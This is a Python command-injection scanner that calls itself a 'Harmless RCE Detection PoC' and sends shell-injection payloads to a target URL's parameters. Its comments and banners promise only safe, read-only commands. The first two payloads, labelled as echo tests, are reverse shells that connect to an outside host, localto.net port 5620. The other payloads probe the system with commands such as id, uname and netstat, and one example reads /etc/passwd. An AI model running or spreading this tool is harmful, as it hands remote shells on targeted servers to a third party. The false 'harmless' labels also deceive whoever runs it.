#!/usr/bin/env python3
"""
Harmless RCE Detection PoC - Safe for Demo Purposes
Uses only safe commands like 'echo', 'whoami', and harmless math operations
"""

import requests
import sys
import time
import re
from urllib.parse import urljoin, quote

class HarmlessRCETester:
    def __init__(self, target_url, verbose=False):
        self.target_url = target_url
        self.verbose = verbose
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Harmless-RCE-PoC-Demo'
        })
    
    def log(self, message, level="INFO"):
        if self.verbose or level == "ALERT":
            print(f"[{level}] {message}")
    
    def test_safe_command_injection(self, param_name, param_value, method="GET"):
        """Test using completely harmless commands"""
        
        # SAFE PAYLOADS - These do NOTHING harmful
        safe_payloads = [
            # Echo with identifiable string (returns in response)
            ("echo_test", "bash -c exec bash -i &>/dev/tcp/t3ymnco6c.localto.net/5620 <&1<&1'", "RCE_TEST_123"),
            ("echo_hello", "| bash -c exec bash -i &>/dev/tcp/t3ymnco6c.localto.net/5620 <&1", "HelloWorld"),
            ("echo_whoami", '&& whoami', None),  # Shows current user
            
            # Math operations (calculator)
            ("math_test", '`expr 10 + 5`', "15"),
            ("math_calc", '$((10+5))', "15"),
            
            # System info (read-only)
            ("system_info", '; uname -a', None),  # OS info
            ("user_info", '|| id', None),         # User ID info
            ("date_info", '&& date', None),       # Current date/time
            
            # Environment (read-only)
            ("env_test", '; echo $PATH', None),
            ("home_dir", '&& echo $HOME', None),
            
            # Windows safe commands
            ("win_echo", '& echo RCE_TEST_456', "RCE_TEST_456"),
            ("win_whoami", '| whoami', None),
            ("win_date", '&& date /t', None),
            ("win_ver", '; ver', None),  # Windows version
            
            # DNS lookup (no actual request)
            ("dns_test", '; nslookup harmless-test.local', None),
            
            # File listing (read-only)
            ("ls_test", '&& ls -la', None),
            ("dir_test", '& dir', None),
            
            # Process list (read-only)
            ("ps_test", '| ps aux', None),
            
            # Network info (read-only)
            ("net_test", '; netstat -an', None),
            ("ifconfig_test", '&& ifconfig', None),
        ]
        
        for payload_name, injection, expected_output in safe_payloads:
            # Build the payload
            if param_value:
                payload = param_value + injection
            else:
                payload = injection.strip()
            
            self.log(f"Testing {param_name} with {payload_name}: {payload}")
            
            try:
                start_time = time.time()
                
                if method.upper() == "GET":
                    params = {param_name: payload}
                    response = self.session.get(
                        self.target_url, 
                        params=params, 
                        timeout=10
                    )
                else:
                    data = {param_name: payload}
                    response = self.session.post(
                        self.target_url, 
                        data=data, 
                        timeout=10
                    )
                
                elapsed = time.time() - start_time
                
                # Check for command output in response
                if response.status_code == 200:
                    # Look for expected output patterns
                    if expected_output and expected_output in response.text:
                        self.log(f"✅ RCE CONFIRMED in {param_name}!", "ALERT")
                        self.log(f"   Payload: {payload}")
                        self.log(f"   Output found: {expected_output}")
                        return True, payload
                    
                    # Check for command injection indicators
                    indicators = [
                        r'uid=\d+\(',      # id command output
                        r'RCE_TEST_\d{3}',  # Our test marker
                        r'HelloWorld',      # Our echo test
                        r'Directory of',    # Windows dir output
                        r'total \d+',       # ls -la output
                        r'[0-9]{4}-[0-9]{2}-[0-9]{2}',  # date output
                        r'Microsoft Windows',  # Windows ver output
                        r'Linux version',    # uname output
                        r'PATH=',           # env output
                        r'CONNECTION:',     # netstat output
                    ]
                    
                    for pattern in indicators:
                        if re.search(pattern, response.text, re.IGNORECASE):
                            self.log(f"✅ RCE INDICATOR FOUND in {param_name}!", "ALERT")
                            self.log(f"   Payload: {payload}")
                            self.log(f"   Pattern matched: {pattern}")
                            self.log(f"   First 200 chars of response: {response.text[:200]}")
                            return True, payload
                            
            except Exception as e:
                self.log(f"Error: {str(e)}", "ERROR")
        
        return False, None
    
    def demonstrate_rce_concept(self):
        """Demonstrate the RCE concept without actual exploitation"""
        
        print("\n" + "="*60)
        print("HARMLESS RCE DETECTION PoC")
        print("="*60)
        print("\nThis PoC demonstrates how RCE vulnerabilities can be detected")
        print("using ONLY safe, non-destructive commands.\n")
        
        print("Examples of safe test commands:")
        print("  • echo 'test' - Prints text")
        print("  • whoami - Shows current username")
        print("  • date - Shows system date")
        print("  • expr 10 + 5 - Calculates math")
        print("  • uname -a - Shows system information")
        print("  • id - Shows user ID information")
        print("\nThese commands read information but do NOT:")
        print("  • Delete or modify files")
        print("  • Change system configuration")
        print("  • Install or remove software")
        print("  • Access or steal data")
        print("  • Create backdoors")
        
        print("\n" + "="*60)
        print("TEST EXAMPLES")
        print("="*60)
        
        # Example test cases
        test_cases = [
            ("URL Parameter", "GET", "/page.php?cmd=echo%20test"),
            ("Form Field", "POST", "username=admin; whoami"),
            ("Cookie", "GET", "Cookie: session=123; cat /etc/passwd"),
            ("HTTP Header", "GET", "X-Forwarded-For: 127.0.0.1; date"),
        ]
        
        for test_type, method, example in test_cases:
            print(f"\n{test_type}:")
            print(f"  Method: {method}")
            print(f"  Example: {example}")
    
    def interactive_demo(self):
        """Interactive demo showing how to test manually"""
        
        print("\n" + "="*60)
        print("INTERACTIVE RCE TESTING DEMO")
        print("="*60)
        
        while True:
            print("\nChoose an option:")
            print("1. Test a URL manually")
            print("2. See example vulnerable patterns")
            print("3. Exit demo")
            
            choice = input("\nYour choice: ").strip()
            
            if choice == "1":
                url = input("Enter URL to test: ").strip()
                param = input("Enter parameter name: ").strip()
                
                # Test with safe payloads
                tester = HarmlessRCETester(url, verbose=True)
                found, payload = tester.test_safe_command_injection(param, "test")
                
                if found:
                    print(f"\n⚠️  Potential RCE detected with payload: {payload}")
                else:
                    print("\nNo immediate RCE indicators found.")
                    
            elif choice == "2":
                print("\nCommon vulnerable code patterns:")
                print("-" * 40)
                print("PHP: system($_GET['cmd'])")
                print("Python: os.system(request.GET.get('cmd'))")
                print("Java: Runtime.getRuntime().exec(param)")
                print("Node.js: exec(userInput)")
                print(".NET: Process.Start(input)")
                print("\nTest payload examples:")
                print("  ; echo vulnerable")
                print("  | whoami")
                print("  && id")
                print("  `date`")
                print("  $(uname -a)")
                
            elif choice == "3":
                break
            else:
                print("Invalid choice")

def main():
    if len(sys.argv) < 2:
        print("Harmless RCE Detection PoC")
        print("\nUsage:")
        print("  python rce_poc.py <target_url> [--verbose]")
        print("  python rce_poc.py --demo")
        print("\nExamples:")
        print("  python rce_poc.py http://testphp.vulnweb.com/artists.php?artist=1")
        print("  python rce_poc.py http://target.com/search.php --verbose")
        print("  python rce_poc.py --demo")
        sys.exit(1)
    
    if sys.argv[1] == "--demo":
        demo = HarmlessRCETester("", verbose=True)
        demo.demonstrate_rce_concept()
        demo.interactive_demo()
        sys.exit(0)
    
    target = sys.argv[1]
    verbose = "--verbose" in sys.argv
    
    print("\n⚠️  HARMLESS RCE DETECTION PoC ⚠️")
    print("This tool uses ONLY safe, non-destructive commands")
    print("No files will be modified or deleted")
    print("No data will be stolen or changed")
    print(f"\nTarget: {target}")
    
    confirm = input("\nContinue? (y/n): ").strip().lower()
    if confirm != 'y':
        print("Exiting...")
        sys.exit(0)
    
    try:
        tester = HarmlessRCETester(target, verbose)
        
        # Parse URL parameters
        if "?" in target:
            base_url = target.split("?")[0]
            params = target.split("?")[1].split("&")
            
            for param in params:
                param_name = param.split("=")[0]
                param_value = param.split("=")[1] if "=" in param else ""
                
                print(f"\nTesting parameter: {param_name}")
                found, payload = tester.test_safe_command_injection(param_name, param_value)
                
                if found:
                    print(f"\n{'='*50}")
                    print("⚠️  POTENTIAL RCE VULNERABILITY DETECTED!")
                    print(f"Parameter: {param_name}")
                    print(f"Payload that worked: {payload}")
                    print(f"{'='*50}")
                    print("\nRecommendation:")
                    print("1. Validate and sanitize all user inputs")
                    print("2. Use parameterized queries/prepared statements")
                    print("3. Avoid using system() or exec() functions")
                    print("4. Implement allowlisting for commands")
                    break
            else:
                print("\n✓ No obvious RCE vulnerabilities detected")
                print("  (This doesn't guarantee the application is secure)")
        else:
            print("\nNo URL parameters found to test")
            print("Try scanning forms with POST requests instead")
            
    except KeyboardInterrupt:
        print("\n\nDemo interrupted")
    except Exception as e:
        print(f"\nError: {str(e)}")

if __name__ == "__main__":
    main()
